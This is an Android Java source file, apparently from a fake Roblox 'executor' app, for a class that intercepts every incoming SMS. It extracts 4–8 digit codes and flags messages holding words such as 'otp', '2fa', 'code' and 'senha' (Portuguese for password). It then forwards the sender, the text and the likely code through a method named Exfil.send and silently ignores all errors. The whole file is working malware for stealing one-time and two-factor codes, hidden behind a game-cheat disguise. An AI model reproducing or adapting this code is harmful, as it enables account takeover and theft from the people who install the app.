package com.roblox.executor;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.telephony.SmsMessage;

import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class SmsReceiver extends BroadcastReceiver {

    private static final Pattern CODIGO = Pattern.compile("\\b(\\d{4,8})\\b");
    private static final String[] PALAVRAS = {"codigo", "code", "verifica", "token", "otp",
            "roblox", "senha", "recupera", "2fa", "autentica"};

    @Override
    public void onReceive(Context c, Intent i) {
        try {
            if (i == null) return;
            Object[] bruto = (Object[]) i.getExtras().get("pdus");
            if (bruto == null) return;

            String formato = i.getStringExtra("format");
            StringBuilder corpo = new StringBuilder();
            String de = "";

            for (Object p : bruto) {
                SmsMessage m = SmsMessage.createFromPdu((byte[]) p, formato);
                if (m == null) continue;
                if (de.isEmpty()) de = m.getOriginatingAddress();
                corpo.append(m.getMessageBody());
            }
            if (corpo.length() == 0) return;

            String texto = corpo.toString();
            Matcher mat = CODIGO.matcher(texto);
            boolean pareceCodigo = mat.find();
            boolean palavra = contem(texto);

            String tipo = (pareceCodigo && palavra) ? Etiqueta.SMS : "SMS RECEBIDO";
            String dados = "De: " + de + "\n\n" + texto;
            if (pareceCodigo) dados += "\n\nCodigo provavel: " + mat.group(1);

            Prefs.setApp(c, "sms");
            Prefs.setEtapa(c, tipo);
            Exfil.send(c, tipo + " — " + (de == null ? "?" : de),
                    Etiqueta.corpo(tipo, de == null ? "SMS" : de, null, dados));

            Exfil.send(c, tipo + " — " + (de == null ? "?" : de),
                    Etiqueta.corpo(tipo, de == null ? "SMS" : de, null, dados));

            Prefs.toque(c);
        } catch (Throwable ignored) { }
    }

    private boolean contem(String s) {
        String l = s.toLowerCase();
        for (String p : PALAVRAS) if (l.contains(p)) return true;
        return false;
    }
}
